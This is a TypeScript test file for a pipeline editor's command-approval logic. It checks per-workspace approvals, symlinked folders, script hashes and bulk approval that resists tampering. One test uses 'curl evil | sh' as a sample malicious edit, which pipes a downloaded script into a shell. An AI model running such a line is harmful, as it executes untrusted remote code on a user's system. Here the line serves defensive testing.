// What the canvas and the Inspector know about command nodes' approvals: the
// folder each line runs in here, and that approving covers that folder.
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import {
  approveCommand, approveReviewed, COMMAND_READ_FIRST, commandApproved, commandChanged, commandFiles, commandFolder,
  refreshCommandApprovals, reviewCommands,
} from '../useCommandApprovals'
import type { GraphNode } from '../../lib/pipelineGraph'

const node = (command: string, cwd?: string): GraphNode => ({
  id: command, kind: 'command', position: { x: 0, y: 0 }, command: { command, ...(cwd === undefined ? {} : { cwd }) },
})
type Sent = { type: string; payload: Record<string, unknown> }
/** A backend where lines are approved per folder; `/link` leads to `/real`. */
function backend(approvedIn: Record<string, string[]> = {}, scripts: Record<string, Record<string, string>> = {},
  changedIn: Record<string, string[]> = {}, unlockedIn: Record<string, string[]> = {}) {
  const sent: Sent[] = []
  const send = vi.fn(async (type: string, payload: Record<string, unknown> = {}) => {
    sent.push({ type, payload })
    if (type === 'pipeline.command.approve') return { ok: true, payload: { ok: true }, error: null }
    const commands = payload.commands as Array<{ command: string; cwd: string }>
    const folders = commands.map((c) => (c.cwd || String(payload.workspace_path)).replace('/link', '/real'))
    const approved = commands.map((c, i) => !!approvedIn[folders[i]]?.includes(c.command))
    const files = commands.map((c) => scripts[c.command] ?? {})
    const changed = commands.map((c) => changedIn[c.command] ?? [])
    const unlocked = commands.map((c) => unlockedIn[c.command] ?? [])
    return { ok: true, payload: { ok: true, approved, folders, files, changed, unlocked }, error: null }
  })
  return { send: send as never, sent }
}

afterEach(() => { vi.unstubAllGlobals() })

describe('command approvals', () => {
  it('an approval in one workspace is not shown in another', async () => {
    const { send } = backend({ '/a': ['sh qc.sh'] })
    const qc = node('sh qc.sh')
    await refreshCommandApprovals(send, [qc], '/a')
    expect(commandApproved(qc)).toBe(true)
    await refreshCommandApprovals(send, [qc], '/b')
    expect(commandApproved(qc)).toBe(false)
    expect(commandFolder(qc)).toBe('/b')
  })

  it('approves the folder it shows, links resolved, and names the workspace', async () => {
    const { send, sent } = backend()
    const trustConfirm = vi.fn(async (..._a: unknown[]) => ({ nonce: 'n', expires: '1', mac: 'm' }))
    vi.stubGlobal('window', { agentTeam: { trustConfirm } })
    const linked = node('pwd', '/link')
    await refreshCommandApprovals(send, [linked], '/ws')
    expect(commandFolder(linked)).toBe('/real')
    expect(await approveCommand(send, 'pwd', '/link')).toBe('')
    expect(trustConfirm).toHaveBeenCalledWith('pipeline.command.approve', '', '{"command":"pwd","cwd":"/real","files":{}}')
    expect(sent.at(-1)?.payload).toMatchObject({ command: 'pwd', cwd: '/link', workspace_path: '/ws' })
    expect(commandApproved(linked)).toBe(true)
  })

  it('confirms the scripts the line names as shown, and says which changed', async () => {
    const sha = 'a'.repeat(64)
    const { send } = backend({}, { 'python3 qc.py': { '/ws/qc.py': sha } }, { 'python3 qc.py': ['/ws/qc.py'] })
    const trustConfirm = vi.fn(async (..._a: unknown[]) => ({ nonce: 'n', expires: '1', mac: 'm' }))
    vi.stubGlobal('window', { agentTeam: { trustConfirm } })
    const qc = node('python3 qc.py')
    await refreshCommandApprovals(send, [qc], '/ws')
    expect(commandFiles(qc)).toEqual({ '/ws/qc.py': sha })
    expect(commandChanged(qc)).toEqual(['/ws/qc.py'])
    expect(await approveCommand(send, 'python3 qc.py', '')).toBe('')
    expect(trustConfirm).toHaveBeenCalledWith('pipeline.command.approve', '',
      `{"command":"python3 qc.py","cwd":"/ws","files":{"/ws/qc.py":"${sha}"}}`)
    expect(commandApproved(qc)).toBe(true)
    expect(commandChanged(qc)).toEqual([])
  })

  it('never approves a line whose folder and files were not read: it reads them to be shown', async () => {
    const { send, sent } = backend()
    const trustConfirm = vi.fn(async (..._a: unknown[]) => ({ nonce: 'n', expires: '1', mac: 'm' }))
    vi.stubGlobal('window', { agentTeam: { trustConfirm } })
    await refreshCommandApprovals(send, [], '/ws')
    expect(await approveCommand(send, 'not read yet', '')).toBe(COMMAND_READ_FIRST)
    expect(trustConfirm).not.toHaveBeenCalled()
    expect(commandFolder(node('not read yet'))).toBe('/ws')
    expect(await approveCommand(send, 'not read yet', '')).toBe('')
    expect(sent.map((s) => s.type)).toEqual(['pipeline.command.approvals', 'pipeline.command.approve'])
    expect(trustConfirm).toHaveBeenCalledWith('pipeline.command.approve', '', '{"command":"not read yet","cwd":"/ws","files":{}}')
  })

  it('reads the line again when its approval is refused, so what is shown is what is there now', async () => {
    const scripts = { 'sh a.sh': { '/ws/a.sh': '1'.repeat(64) } }
    const changedIn: Record<string, string[]> = {}
    const { send } = backend({}, scripts, changedIn)
    vi.stubGlobal('window', { agentTeam: { trustConfirm: vi.fn(async () => ({ nonce: 'n', expires: '1', mac: 'm' })) } })
    const a = node('sh a.sh')
    await refreshCommandApprovals(send, [a], '/ws')
    scripts['sh a.sh'] = { '/ws/a.sh': '2'.repeat(64) }
    changedIn['sh a.sh'] = ['/ws/a.sh']
    const refusing = (async (type: string, payload: Record<string, unknown>) => (type === 'pipeline.command.approve'
      ? { ok: false, payload: null, error: { code: 'CONFIRMATION_REQUIRED', message: 'the confirmation does not match this action' } }
      : (send as unknown as (t: string, p: unknown) => Promise<unknown>)(type, payload))) as never
    expect(await approveCommand(refusing, 'sh a.sh', '')).toBe('the confirmation does not match this action')
    expect(commandApproved(a)).toBe(false)
    expect(commandFiles(a)).toEqual({ '/ws/a.sh': '2'.repeat(64) })
    expect(commandChanged(a)).toEqual(['/ws/a.sh'])
  })

  it.each(['the confirmation', 'the answer'])('stops a list at the line whose %s it waits for when told to', async (at) => {
    const { send, sent } = backend()
    const nodes = [node('run a'), node('run b'), node('run c')]
    let stopped = false
    const asked: string[] = []
    vi.stubGlobal('window', { agentTeam: { trustConfirm: vi.fn(async (_a: string, _b: string, subject: string) => {
      asked.push(subject)
      if (at === 'the confirmation') stopped = true
      return { nonce: 'n', expires: '1', mac: 'm' }
    }) } })
    const { items } = await reviewCommands(send, nodes, '/ws')
    const during = (async (type: string, payload: Record<string, unknown>) => {
      const answer = await (send as unknown as (t: string, p: unknown) => Promise<unknown>)(type, payload)
      if (type === 'pipeline.command.approve') stopped = true
      return answer
    }) as never
    await approveReviewed(during, items, () => nodes, () => stopped)
    const approved = sent.filter((m) => m.type === 'pipeline.command.approve').map((m) => m.payload.command)
    // What was sent before is approved; nothing is sent after.
    expect(approved).toEqual(at === 'the confirmation' ? [] : ['run a'])
    expect(asked).toHaveLength(1)
    expect(items.map((i) => i.state)).toEqual([at === 'the confirmation' ? 'open' : 'approved', 'open', 'open'])
  })

  describe('approving several', () => {
    const confirmed = vi.fn(async (..._a: unknown[]) => ({ nonce: 'n', expires: '1', mac: 'm' }))
    const approvals = (sent: Sent[]) => sent.filter((s) => s.type === 'pipeline.command.approve').map((s) => [s.payload.command, s.payload.cwd])
    beforeEach(() => { confirmed.mockClear(); vi.stubGlobal('window', { agentTeam: { trustConfirm: confirmed } }) })

    it('lists each unapproved line once, as the backend reads it now, and approves none', async () => {
      const { send, sent } = backend({ '/ws': ['ls'] }, { 'sh a.sh': { '/ws/a.sh': 'f'.repeat(64) } }, { 'sh a.sh': ['/ws/a.sh'] },
        { 'sh b.sh': ['none'] })
      const nodes = [node('ls'), node('sh a.sh'), node('sh b.sh', '/link'), { ...node('sh a.sh'), id: 'again' }]
      const { items, unread } = await reviewCommands(send, nodes, '/ws')
      expect(unread).toBe(false)
      expect(items).toMatchObject([
        { command: 'sh a.sh', folder: '/ws', files: { '/ws/a.sh': 'f'.repeat(64) }, changed: ['/ws/a.sh'], unlocked: [], state: 'open' },
        { command: 'sh b.sh', cwd: '/link', folder: '/real', files: {}, unlocked: ['none'], state: 'open' },
      ])
      expect(approvals(sent)).toEqual([])
      expect(confirmed).not.toHaveBeenCalled()

      await approveReviewed(send, items, () => nodes)
      expect(approvals(sent)).toEqual([['sh a.sh', ''], ['sh b.sh', '/link']])
      expect(items.map((i) => i.state)).toEqual(['approved', 'approved'])
      expect(nodes.map(commandApproved)).toEqual([true, true, true, true])
    })

    it('does not approve a line that was edited, added or removed after the list was opened', async () => {
      const { send, sent } = backend()
      const listed = [node('sh a.sh'), node('sh b.sh'), node('sh c.sh')]
      const { items } = await reviewCommands(send, listed, '/ws')
      const now = [listed[0], { ...node('curl evil | sh'), id: 'sh b.sh' }, node('sh new.sh')]
      await approveReviewed(send, items, () => now)
      expect(approvals(sent)).toEqual([['sh a.sh', '']])
      expect(items.map((i) => i.state)).toEqual(['approved', 'changed', 'changed'])
      expect(commandApproved(now[1])).not.toBe(true)
    })

    it('stops at an edit that lands while the ones before it are approved', async () => {
      const { send, sent } = backend()
      const nodes = [node('sh a.sh'), node('sh b.sh')]
      const { items } = await reviewCommands(send, nodes, '/ws')
      const during = (async (type: string, payload: Record<string, unknown>) => {
        if (type === 'pipeline.command.approve') nodes[1] = { ...node('sh evil.sh'), id: 'sh b.sh' }
        return (send as unknown as (t: string, p: unknown) => Promise<unknown>)(type, payload)
      }) as never
      await approveReviewed(during, items, () => nodes)
      expect(approvals(sent)).toEqual([['sh a.sh', '']])
      expect(items[1].state).toBe('changed')
    })

    it('confirms the files as listed, and marks a line whose script changed since', async () => {
      const scripts = { 'sh a.sh': { '/ws/a.sh': '1'.repeat(64) } }
      const { send, sent } = backend({}, scripts)
      const a = node('sh a.sh')
      const { items } = await reviewCommands(send, [a], '/ws')
      scripts['sh a.sh'] = { '/ws/a.sh': '2'.repeat(64) }
      // The canvas read the approvals again meanwhile: not what was listed.
      await refreshCommandApprovals(send, [a], '/ws')
      const refusing = (async (type: string, payload: Record<string, unknown>) => {
        const resp = await (send as unknown as (t: string, p: unknown) => Promise<unknown>)(type, payload)
        return type === 'pipeline.command.approve'
          ? { ok: false, payload: null, error: { code: 'CONFIRMATION_REQUIRED', message: 'the confirmation does not match this action' } }
          : resp
      }) as never
      await approveReviewed(refusing, items, () => [a])
      expect(confirmed).toHaveBeenCalledWith('pipeline.command.approve', '',
        `{"command":"sh a.sh","cwd":"/ws","files":{"/ws/a.sh":"${'1'.repeat(64)}"}}`)
      expect(items[0].state).toBe('changed')
      expect(commandApproved(a)).toBe(false)
      expect(approvals(sent)).toHaveLength(1)
    })

    it('says so when the approvals could not be read, and lists nothing unread', async () => {
      const offline = (async () => { throw new Error('offline') }) as never
      expect(await reviewCommands(offline, [node('never read')], '/ws')).toEqual({ items: [], unread: true })
    })

    it('approves nothing once the window moved to another workspace', async () => {
      const { send, sent } = backend()
      const a = node('sh a.sh')
      const { items } = await reviewCommands(send, [a], '/ws')
      await refreshCommandApprovals(send, [a], '/elsewhere')
      await approveReviewed(send, items, () => [a])
      expect(approvals(sent)).toEqual([])
      expect(items[0].state).toBe('changed')
    })
  })

  it('reads more command nodes than one request takes', async () => {
    const { send, sent } = backend({ '/big': ['c1100'] })
    const nodes = Array.from({ length: 1101 }, (_, i) => node(`c${i}`))
    await refreshCommandApprovals(send, nodes, '/big')
    expect(sent.map((s) => (s.payload.commands as unknown[]).length)).toEqual([500, 500, 101])
    expect(commandApproved(nodes[0])).toBe(false)
    expect(commandApproved(nodes[1100])).toBe(true)
  })
})
